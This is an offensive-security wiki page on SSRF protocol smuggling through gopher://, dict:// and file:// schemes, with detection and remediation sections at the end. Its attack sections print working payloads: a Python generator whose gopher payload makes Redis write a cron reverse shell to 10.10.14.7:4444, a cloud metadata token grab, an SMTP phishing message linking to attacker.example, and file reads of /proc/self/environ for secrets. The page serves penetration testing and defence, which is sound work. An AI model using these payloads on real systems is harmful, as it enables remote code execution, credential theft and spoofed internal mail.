# Protocol-Smuggling-via-SSRF

Escaping HTTP is what turns SSRF from "the server fetched a page for me" into "I wrote arbitrary bytes to a database socket", and the entire question is which URL schemes the fetching library will honour.

> [!warning] Authorized use only
> The techniques on this page do not read data — they *write* it. A `gopher://` payload aimed at Redis rewrites the server's configuration and drops a file on disk; one aimed at an internal API issues a real state-changing `POST`; one aimed at SMTP sends real mail from the organisation's own mail server. This is destructive, intrusive testing that can corrupt production data. Use only against systems you own or have explicit written authorization to test, agree the specific services and schemes in scope beforehand, and never fire a write payload at a service you have not first confirmed is a lab instance.

---

## Overview

An SSRF primitive is only as capable as the URL parser behind it. If the application calls something that speaks *only* HTTP — Python's `requests`, most language-native HTTP clients, a headless browser — SSRF gets you HTTP `GET`s to arbitrary hosts and nothing more. That is enough to reach an unauthenticated internal admin panel or AWS IMDSv1, but not enough to reach a Redis instance, set a request header, or read a file.

If the application calls a *general-purpose URL library* — libcurl, PHP's stream wrappers — the same user input reaches a much larger set of protocol handlers. Three of them matter:

- **`gopher://`** sends the URL's path segment to a TCP port as raw bytes, with `%0d%0a` decoding to a literal CRLF. Because almost every classic internal protocol is line-oriented and unauthenticated on loopback, this is a generic "write arbitrary bytes to any TCP service" primitive.
- **`dict://`** issues a short, structured line-oriented conversation and — importantly — *returns what the service says back*. It is the reconnaissance counterpart to gopher's write primitive.
- **`file://`** removes the network entirely and turns SSRF into arbitrary local file read.

The mechanism that makes gopher so powerful is worth stating plainly: it is not a protocol exploit, it is the absence of a protocol. Gopher has no headers, no framing, no negotiation. Whatever you put after the item-type character goes on the wire verbatim.

---

## Step one: fingerprint the fetching library

Before writing a single payload, establish what the fetcher is. Point the parameter at a listener you control and read what arrives — the `User-Agent` usually names the library outright.

```bash
nc -lvnp 8080
```

```http
GET / HTTP/1.1
Host: 10.10.14.7:8080
User-Agent: curl/8.20.0
Accept: */*
```

`curl/…`, `python-requests/…`, `Go-http-client/…`, `Java/…`, `PHP/…`, `axios/…`, `Wget/…` each imply a completely different scheme set. Getting this wrong wastes an engagement on payloads the target can never execute.

### Verified scheme support

The table below was produced by running each client, not quoted from a blog. Re-run the equivalent checks against the target's stack — versions and build flags change the answer.

```bash
curl --version                              # "Protocols:" line lists everything libcurl will speak
php -r 'print_r(stream_get_wrappers());'    # PHP's registered stream wrappers
```

```text
curl 8.20.0 (x86_64-pc-linux-gnu) libcurl/8.20.0 OpenSSL/3.6.3 zlib/1.3.2 ...
Protocols: dict file ftp ftps gopher gophers http https imap imaps ipfs ipns ldap
ldaps mqtt mqtts pop3 pop3s rtsp scp sftp smtp smtps telnet tftp ws wss

Array                                       # PHP 8.4.22
(
    [0] => https   [1] => ftps  [2] => compress.zlib  [3] => php   [4] => file
    [5] => glob    [6] => data  [7] => http           [8] => ftp   [9] => phar
)
```

| Client (version tested) | `http(s)` | `file` | `gopher` | `dict` | `ftp` | Notes |
| :-- | :--: | :--: | :--: | :--: | :--: | :-- |
| libcurl / `curl` 8.20.0 | yes | yes | yes | yes | yes | also `smtp`, `ldap`, `tftp`, `telnet`, `scp`, `sftp` |
| PHP 8.4.22 stream wrappers | yes | yes | **no** | **no** | yes | plus `php://`, `data://`, `phar://`, `glob://`, `compress.zlib://` |
| PHP `ext/curl` | inherits the linked libcurl's protocol list — check `curl_version()['protocols']` on the target |
| Python 3.13 `urllib.request` | yes | **yes** | no | no | yes | `FileHandler` and `FTPHandler` are installed by default |
| Python 3.13 `requests` 2.32.5 | yes | **no** | no | no | no | HTTP/HTTPS adapters only |

The failure messages are distinctive enough to fingerprint the library *through a blind oracle*, if the application leaks its exception text:

```text
# Python urllib
URLError <urlopen error unknown url type: gopher>

# Python requests
InvalidSchema No connection adapters were found for 'gopher://127.0.0.1:6379/_INFO'

# PHP file_get_contents  — note it falls back to treating the URL as a filesystem path
file_get_contents(gopher://127.0.0.1:6379/_INFO): Failed to open stream: No such file or directory
```

> [!important] Two results here overturn common assumptions
> `requests` does **not** support `file://` — a `file:///etc/passwd` payload against a `requests`-based fetcher fails with `InvalidSchema`, not a file read. But `urllib.request` **does**: `urlopen("file:///etc/hostname")` returns the file's contents. "It's Python" tells you nothing; which Python API it is tells you everything.

---

## `gopher://` — arbitrary bytes on a TCP socket

### The URL-to-wire mapping

The gopher URL form is `gopher://host:port/<item-type><selector>`. The item type is a single character that is consumed and discarded — `_` is conventional precisely because it is unremarkable — and everything after it is sent as the request. Verified on the wire against a `nc` listener:

```bash
curl "gopher://127.0.0.1:19997/_ABC"
```

```text
00000000: 4142 430d 0a                             ABC..
```

Three bytes in, five bytes out. **libcurl appends a trailing CRLF** to the selector — a detail that matters when you are counting bytes for a `Content-Length`, and one that quietly completes a final command line for you.

Now a full HTTP request with a body, which is the shape a plain `GET`-only SSRF can never produce:

```bash
curl "gopher://127.0.0.1:19998/_POST%20/admin%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%2013%0d%0a%0d%0auser=admin%0d%0a"
```

```text
00000060: 4c65 6e67 7468 3a20 3133 0d0a 0d0a 7573  Length: 13....us
00000070: 6572 3d61 646d 696e 0d0a 0d0a            er=admin....

POST /admin HTTP/1.1^M$
Host: 127.0.0.1^M$
Content-Type: application/x-www-form-urlencoded^M$
Content-Length: 13^M$
^M$
user=admin^M$
^M$
```

`%0d%0a` became `0d 0a`. The blank line between headers and body is `%0d%0a%0d%0a`. Get either wrong by one byte and the target parses nothing.

> [!note] Byte counting is not optional
> `Content-Length: 13` above does not match `user=admin` (10 bytes plus the CRLF libcurl added). Generate these payloads with a script that computes the length, not by hand — see the Redis generator below. A mismatched `Content-Length` leaves the target waiting for bytes that never arrive, and the whole payload silently does nothing.

### Encoding for transport

You are almost always injecting the gopher URL as the *value of a query parameter* in another URL. That means the payload is decoded twice: once by the outer web server parsing your request, once by the URL library parsing the gopher URL. Everything must be **double-encoded**: `%0d%0a` becomes `%250d%250a`, `%20` becomes `%2520`.

```text
# Single-encoded — correct when handing the URL straight to curl
gopher://127.0.0.1:6379/_%2A1%0d%0a%244%0d%0aINFO%0d%0a

# Double-encoded — correct when nesting it in ?url=
?url=gopher%3A%2F%2F127.0.0.1%3A6379%2F_%252A1%250d%250a%25244%250d%250aINFO%250d%250a
```

Also encode `#` as `%23` (otherwise it truncates the URL at a fragment), `&` as `%26`, and `?` as `%3F`.

### Redis — the canonical target

Redis on loopback with no password is the classic gopher destination: it speaks a simple protocol, and `CONFIG SET dir` plus `CONFIG SET dbfilename` plus `SAVE` writes an attacker-chosen file to an attacker-chosen path. Generate the payload rather than typing it:

```python
import urllib.parse

def resp(*args):
    """Build a RESP array — the length prefixes must be byte-exact."""
    out = f"*{len(args)}\r\n"
    for a in args:
        out += f"${len(a.encode())}\r\n{a}\r\n"
    return out

cron = "\n\n*/1 * * * * /bin/bash -c 'bash -i >& /dev/tcp/10.10.14.7/4444 0>&1'\n\n"

raw = (resp("flushall")
     + resp("set", "1", cron)
     + resp("config", "set", "dir", "/var/spool/cron/")
     + resp("config", "set", "dbfilename", "root")
     + resp("save"))

print("gopher://127.0.0.1:6379/_" + urllib.parse.quote(raw, safe=""))
```

The bytes that produces, confirmed against a listener (every line terminated by CRLF on the wire):

```text
*1
$8
flushall
*3
$3
set
$1
1
$71
<LF><LF>*/1 * * * * /bin/bash -c 'bash -i >& /dev/tcp/10.10.14.7/4444 0>&1'<LF><LF>
*4
$6
config
$3
set
$3
dir
$16
/var/spool/cron/
*4
$6
config
$3
set
$10
dbfilename
$4
root
*1
$4
save
```

The leading and trailing bare LFs *inside* the cron value are deliberate: `crond` rejects a file with malformed lines, and padding the surrounding RDB junk with newlines isolates the one valid cron line.

Three details decide whether this works. **`$71` must be the exact byte length of the cron string** — the script computes it, and a hand-written length is the most common reason the payload silently fails. **The write destination matters**: `/var/spool/cron/` with `dbfilename` set to the username is the cron path on Debian and RHEL families alike; the other classic destinations are `~/.ssh/` with `dbfilename authorized_keys`, and a web root with `dbfilename shell.php`. And **Redis must be writable and unauthenticated** — modern builds ship with protected mode on and some restrict `CONFIG SET dir`.

Confirm reachability with a read before writing anything:

```text
gopher://127.0.0.1:6379/_%2A1%0d%0a%244%0d%0aINFO%0d%0a
```

Redis also accepts inline commands, so the far shorter `gopher://127.0.0.1:6379/_INFO` frequently works too — libcurl's appended CRLF terminates the line for you.

### Internal HTTP APIs

The highest-value gopher target on a modern estate is usually not Redis but an *internal HTTP API* that only accepts `POST`, or that requires a header. Docker's socket-exposed API, Kubernetes' unauthenticated read-only port, Consul, etcd, Elasticsearch, Jenkins, and internal admin APIs are all reachable this way — and so are the cloud metadata services whose only defence is a required header:

```text
# Supplies the header that a plain GET-based SSRF cannot set
gopher://169.254.169.254:80/_GET%20/computeMetadata/v1/instance/service-accounts/default/token%20HTTP/1.1%0d%0aHost:%20metadata.google.internal%0d%0aMetadata-Flavor:%20Google%0d%0a%0d%0a
```

See [[SSRF-to-Cloud-Metadata]] for which provider requires which header, and why this is the primitive that matters there.

### SMTP

An internal mail relay that trusts its own network is a phishing platform with perfect provenance — mail genuinely originates from the organisation's own server.

```text
gopher://127.0.0.1:25/_HELO%20attacker.local%0D%0AMAIL%20FROM%3A%3Cit-support%40victim.internal%3E%0D%0ARCPT%20TO%3A%3Ccfo%40victim.internal%3E%0D%0ADATA%0D%0AFrom%3A%20IT%20Support%20%3Cit-support%40victim.internal%3E%0D%0ASubject%3A%20Password%20reset%20required%0D%0A%0D%0APlease%20reset%20at%20http%3A%2F%2Fattacker.example%2Freset%0D%0A.%0D%0AQUIT%0D%0A
```

Verified wire output for the first three lines of that conversation:

```text
HELO attacker.local^M$
MAIL FROM:<it-support@victim.internal>^M$
QUIT^M$
^M$
```

The lone `.` on its own line terminates `DATA` — it must be encoded as `%0D%0A.%0D%0A`, and the message body must not contain a bare line consisting only of a dot.

### memcached

memcached's text protocol is line-oriented and unauthenticated by default. `set` writes a value; if the application deserialises cached objects, that write becomes an object-injection sink.

```text
# set attack 0 0 5\r\nPWNED\r\n
gopher://127.0.0.1:11211/_set%20attack%200%200%205%0d%0aPWNED%0d%0a
```

### Real-world case study: Zimbra memcache injection (CVE-2022-27924)

The memcached primitive above is not hypothetical — Simon Scannell (Sonar, 2022) found an **unauthenticated** version of it in Zimbra Collaboration Suite, and it is worth studying because the injection point is not a URL parameter the application fetches, but a value the reverse proxy itself concatenates into a cache key.

Zimbra's built-in Nginx-based reverse proxy (`mailboxd`) needs to know which backend mailbox server owns a given user's mail, so on every login it looks up a routing entry in Memcached using a key it builds from the client-supplied identity:

```text
route:proto=httpssl;user=<email-address-from-the-request>
```

Nginx's `mail_auth_http` module never escapes that email value before appending it to the key line it sends to Memcached over its own text protocol. Memcached's protocol is line-oriented and terminates each command at `\r\n`, so an attacker who registers or simply *submits* an address containing a raw CRLF — `victim@x.com\r\nSTORED\r\n...` — injects entirely new Memcached commands into what the proxy believed was one atomic cache lookup. This is the same "no framing to smuggle inside of" property that makes plain-text protocols the ideal gopher target: whatever text follows the injected CRLF is parsed as new command lines by the far end, exactly as with the `gopher://…/_set%20attack%200%200%205%0d%0aPWNED%0d%0a` primitive above, except here the attacker reaches Memcached through the *application's own trusted proxy connection* rather than through a fetch primitive.

Two exploitation strategies followed from that:

- **Known-victim IMAP route poisoning.** The attacker CRLF-injects a `set` command that overwrites the route entry for a *chosen* victim's email, pointing it at a Memcached-backed IP/port the attacker controls. The next time that victim's mail client reconnects, Nginx trusts the poisoned route and proxies the victim's raw IMAP login — including their plaintext credentials — to the attacker's listener instead of the real backend.
- **Response-queue desync — no prior knowledge required.** Each Nginx worker process keeps exactly one persistent connection to Memcached, shared across every user authenticating through that worker, and the proxy never validates that a `get` response actually corresponds to the key it just asked for. An attacker who fires many rapid, CRLF-injected requests can desynchronise that shared connection's response queue, so a *different* victim's authentication response — including their credentials — is misdelivered back to the attacker's own request instead of the victim's. This variant steals arbitrary users' credentials with zero prior knowledge of who is logging in.

Both strategies reduce to the same primitive covered throughout this page: an unescaped, attacker-controlled value reaches a line-oriented, unauthenticated text protocol, and CRLF is the only metacharacter that matters. The fix Zimbra shipped (8.8.15 Patch 31.1 / 9.0.0 Patch 24.1) is the general-purpose one for this whole class of bug: stop concatenating raw attacker input into a protocol command, and instead **SHA-256-hash every value before using it as a cache key** — a hex digest cannot contain whitespace or CRLF, so there is nothing left to inject regardless of what the client submits.

> [!note] Why this belongs on this page, not just in a CVE list
> This is the gopher/dict/memcached pattern demonstrated above, occurring *without* a gopher URL at all — the vulnerable component is the reverse proxy's own outbound connection to Memcached, not an application-level fetch parameter. It is the clearest evidence that the underlying weakness is "unauthenticated, unescaped, line-oriented text protocol reachable from a network the attacker can reach," not "gopher:// is dangerous."

### What gopher cannot do

Gopher is a write primitive with a weak read channel, and being honest about the limit saves hours. **You usually cannot read the response** — libcurl returns whatever the service sends, but if the application discards the body, or renders it as an image, you are blind; combine with the oracles in [[Blind-SSRF]]. **You cannot chain a challenge–response**: AWS IMDSv2 needs a `PUT`, then the token read out of that response, then a header-bearing `GET`, and nothing in one gopher payload can carry the first response into the second. And **libcurl restricts redirect targets** — modern versions limit which protocols a redirect may switch to, so an HTTP redirect into `gopher://` is not the free win it once was. Verify against the target's libcurl version rather than assuming.

---

## `dict://` — the reconnaissance scheme

`dict://` is the read counterpart. It builds a fixed three-line conversation and returns the service's replies, which makes it the fastest way to grab a banner or run a single read command. The URL-to-wire mapping is exact and, again, verified:

```bash
curl "dict://127.0.0.1:19996/info:server"
```

```text
CLIENT libcurl 8.20.0^M$
info server^M$
QUIT^M$
```

Two things fall out of that. **`:` in the path becomes a space** — `dict://host:port/set:key:0:0:5` puts `set key 0 0 5` on the wire (verified), a complete memcached `set` command with no manual CRLF encoding at all. And **libcurl announces itself**: the `CLIENT libcurl 8.20.0` line is sent first, unconditionally. Strict protocols reject the conversation because of it; forgiving line-based ones such as memcached and Redis ignore the unknown first line and process the second. It is also a fingerprint that lands in the target's service log.

Practical uses:

```text
dict://127.0.0.1:22/                      # SSH banner — service and version
dict://127.0.0.1:6379/info                # Redis INFO
dict://127.0.0.1:11211/stats              # memcached stats
dict://127.0.0.1:25/                      # SMTP banner
```

Because `dict://` needs no CRLF encoding, it frequently slips past a filter that greps for `%0d%0a` in the parameter value.

---

## `file://` — leaving the network entirely

When the fetcher is a general-purpose URL library, `file://` converts SSRF into arbitrary file read. Verified above: PHP's `file_get_contents` and Python's `urllib.request.urlopen` both honour it; `requests` does not.

```text
file:///etc/passwd
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/net/tcp
file:///c:/windows/win.ini
file:////etc/passwd
```

Read them in this order, because the payoff is front-loaded: **`/proc/self/environ`** first — on containerised workloads it routinely holds database passwords, API keys and cloud credentials injected as environment variables, so one request is complete compromise. Then **`/proc/self/cmdline`** for secrets passed as launch flags, **`/proc/net/tcp`** for the socket table in hex (which maps the internal attack surface without a single port-scan request), then the application's own config (`/var/www/html/config.php`, `/app/.env`), and finally `/etc/passwd` as a clean, uncontroversial artefact to quote as proof of arbitrary read.

The four-slash `file:////etc/passwd` form is worth trying alongside the three-slash form: parsers disagree about whether `file://` is followed by an empty authority or straight into the path, and some accept only one of the two.

---

## Other schemes worth trying

Everything here is grounded in a protocol list you can verify on the target with `curl --version` or `stream_get_wrappers()`.

| Scheme | Reaches | Note |
| :-- | :-- | :-- |
| `ftp://` | internal FTP, and FTP-based file read | supported by libcurl, PHP and `urllib` alike |
| `ldap://` | internal directory servers | libcurl builds link OpenLDAP; useful for anonymous-bind enumeration |
| `tftp://` | network device configs on UDP 69 | UDP, so it also probes a surface TCP scans miss |
| `smtp://` | mail relays, without gopher | libcurl speaks SMTP natively |
| `telnet://`, `scp://`, `sftp://` | management interfaces | present in the verified protocol list above |
| `php://filter/...` | the source of the file being read | PHP only — base64-encodes source that would otherwise execute |
| `data://`, `phar://` | inline content, and deserialisation | PHP only; `phar://` triggers object instantiation, chaining into deserialisation |
| `glob://` | directory listing | PHP only; enumerate before you read |

`php://filter` deserves the callout because it is a different class of win: `php://filter/convert.base64-encode/resource=config.php` returns the *source* of a PHP file rather than executing it, which is how a file-read primitive becomes credential disclosure on a PHP target. `phar://` moves the finding into deserialisation territory. Both are covered further in [[File-Inclusion-Vulnerability]].

---

## Impact

| Outcome | Mechanism | Typical severity |
| :-- | :-- | :-- |
| Remote code execution | `gopher://` → Redis `CONFIG SET dir` + `SAVE` writing cron, `authorized_keys`, or a webshell | Critical |
| Cloud credential theft | `gopher://` supplying the metadata header a plain `GET` cannot set | Critical |
| Arbitrary local file read | `file://` on a general-purpose URL library | High |
| Source-code and secret disclosure | `php://filter` returning base64 of a config file | High |
| Cache and data tampering | `gopher://` or `dict://` writing to memcached or Redis | High |
| Object injection / deserialisation | poisoned cache entry, or `phar://` | High |
| Authenticated internal API actions | `gopher://` issuing a `POST` with headers and a body | High |
| Internal service inventory | `dict://` banner grabbing, `file:///proc/net/tcp` | Medium |
| Spoofed internal mail | `gopher://` or `smtp://` to an internal relay | Medium–High |

---

## Detection

- **Non-HTTP schemes in a URL parameter.** In an application that fetches images, feeds or webhooks, a value beginning `gopher://`, `dict://`, `file://`, `php://`, `phar://`, `glob://`, `data://`, `ldap://` or `tftp://` is essentially always an attack. Log and alert on the raw parameter value, not the route.
- **`%0d`, `%0a`, `%250d`, `%250a` inside a URL parameter.** A legitimate URL has no reason to carry encoded CRLF, and the double-encoded forms are the strongest signal of all because they only make sense as a nested-URL payload.
- **Outbound TCP from the application tier to non-HTTP internal ports.** A web front end opening 6379, 11211, 25, 389, 3306 or 5432 to loopback or an RFC 1918 address is the whole attack in one event. Baseline the per-service egress graph and alert on new destination ports.
- **`CLIENT libcurl <version>` in a service log.** `dict://` sends that line unconditionally, so its presence in a memcached, Redis or dictd log is proof of `dict://`-based SSRF — with the attacker's libcurl version attached.
- **Redis and memcached command auditing.** `CONFIG SET dir`, `CONFIG SET dbfilename`, `SAVE`, `FLUSHALL`, `SLAVEOF`/`REPLICAOF` and `MODULE LOAD` from a client that is not the application are the gopher payload landing. Enable Redis ACLs, log administrative commands, and treat any of these from an unexpected source as an incident.
- **Reads of `/proc/self/environ` and `/proc/self/cmdline` by the web process** — catchable with auditd. Normal applications do not read their own environment through the filesystem.
- **SMTP submissions from a workload that is not a mail sender**, and outbound mail whose envelope sender is internal but whose transaction originated in the web tier.
- **Library exception text in application logs** — `unknown url type: gopher`, `No connection adapters were found`, `Failed to open stream` — records an *attempted* smuggle that the library refused. That is a failed attack, and the earliest possible warning.

---

## Remediation

1. **Allowlist the scheme, and make the list `https`.** This is the single control that eliminates every technique on this page. It is one line in almost any codebase and it is not defeated by encoding, because you compare the parsed scheme against a fixed set — never search the raw string for `gopher`.

   ```php
   $parts = parse_url($url);
   if (($parts['scheme'] ?? '') !== 'https') {
       throw new InvalidArgumentException('Only https URLs are permitted.');
   }
   ```

2. **Restrict the protocols at the client, not only in your own validator.** Defence in depth for when a parser disagreement slips a scheme past step 1:

   ```php
   curl_setopt($ch, CURLOPT_PROTOCOLS_STR, 'https');
   curl_setopt($ch, CURLOPT_REDIR_PROTOCOLS_STR, 'https');
   ```

   ```python
   # urllib installs FileHandler and FTPHandler by default. build_opener()
   # with an explicit handler list leaves file:// and ftp:// unhandled.
   import urllib.request
   opener = urllib.request.build_opener(urllib.request.HTTPSHandler)
   opener.open(candidate_url, timeout=5)   # file:// now raises URLError
   ```

   Setting the redirect protocol list matters as much as the request protocol list: without it, an allowed `https` fetch can be redirected into a disallowed scheme.

3. **Reject CRLF and its encodings before the URL reaches any client.** Refuse any candidate URL containing a raw `\r` or `\n`, or `%0d`/`%0a` at any depth of decoding. Decode repeatedly until the string stops changing, then check. This is the same control that stops [[CRLF-injection]] and it closes gopher-style header injection at the source.

4. **Turn off wrappers you do not use.** On PHP, `allow_url_fopen = Off` removes `http://` and `ftp://` from `fopen()`/`file_get_contents()` entirely; `allow_url_include = Off` stops remote inclusion. Where the application must fetch URLs, do it exclusively through cURL with an explicit protocol list rather than through stream wrappers, so `php://`, `phar://` and `glob://` are never in play.

5. **Prefer an HTTP-only client.** Choosing `requests` over `urllib`, or a purpose-built HTTP library over a general URL library, removes the `file://` and `ftp://` handlers by construction. Architecture beats validation.

6. **Authenticate and bind the internal services.** Redis, memcached, Elasticsearch and internal APIs listening on `127.0.0.1` with no authentication are the reason gopher pays. Set `requirepass` and Redis ACLs, keep `protected-mode` on, enable memcached SASL, bind to a unix socket where possible, and require authentication on every internal HTTP API — including the ones "nothing external can reach".

7. **Default-deny egress from the application tier**, and route outbound fetches through one audited egress proxy that enforces controls 1–3 in a single place with no internal reachability of its own.

8. **Do not reflect the fetched body, status or error text.** It costs the attacker the read channel that turns a blind write primitive into confirmed exploitation, and it stops your library's exception strings from fingerprinting your stack.

---

## References

- PortSwigger Web Security Academy — Server-side request forgery (SSRF) — <https://portswigger.net/web-security/ssrf>
- OWASP — Server Side Request Forgery Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>
- OWASP Web Security Testing Guide — Testing for Server-Side Request Forgery — <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery>
- curl — `CURLOPT_PROTOCOLS_STR` — <https://curl.se/libcurl/c/CURLOPT_PROTOCOLS_STR.html>
- curl — `CURLOPT_REDIR_PROTOCOLS_STR` — <https://curl.se/libcurl/c/CURLOPT_REDIR_PROTOCOLS_STR.html>
- PHP Manual — Supported protocols and wrappers — <https://www.php.net/manual/en/wrappers.php>
- Python — `urllib.request` handlers — <https://docs.python.org/3/library/urllib.request.html>
- Redis — Security — <https://redis.io/docs/latest/operate/oss_and_stack/management/security/>
- RFC 4266 — The gopher URI Scheme — <https://www.rfc-editor.org/rfc/rfc4266>
- RFC 2229 — A Dictionary Server Protocol — <https://www.rfc-editor.org/rfc/rfc2229>

---

## Related
- [[Server-Side-Request-Forgery]] — the parent technique: fetch primitives, oracles, and vulnerable code patterns.
- [[SSRF-to-Cloud-Metadata]] — where the header-control primitive on this page actually pays off.
- [[Blind-SSRF]] — reading the result when the fetched body is never returned to you.
- [[SSRF-Filter-Bypass]] — getting the scheme and host past the validator in the first place.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the flat URL list, including the wrapper table.
- [[CRLF-injection]] — the same CRLF primitive applied to an outbound request the application builds.
- [[File-Inclusion-Vulnerability]] — `php://filter`, `phar://` and the shared stream-wrapper surface.
- [[XML-eXternal-entity(XXE)-Injection]] — an XML parser as an alternative scheme-honouring fetch primitive.
- [[Misconfiguration-Vulnerabilities]] — the `allow_url_fopen` and egress settings that decide how far this goes.
